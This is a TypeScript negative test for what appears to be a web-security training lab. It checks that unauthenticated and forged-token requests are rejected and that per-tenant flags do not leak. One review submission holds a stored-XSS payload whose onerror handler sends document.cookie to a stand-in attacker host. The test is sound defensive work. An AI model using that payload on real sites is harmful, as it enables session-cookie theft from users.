import { assert, type Ctx } from '../../cli/harness.ts';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  await c.post('/site/reviews', {
    name: 'n',
    text: '<img src=x onerror="fetch(`https://exploit.attacker.example/c?`+document.cookie)">',
  });
  clean(await c.post('/exploit-server/deliver', {}), 'payload in review text');
  clean(await c.get('/site/moderate'), 'learner opening the queue');
  clean(await c.get('/site/reviews'), 'public reviews');
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
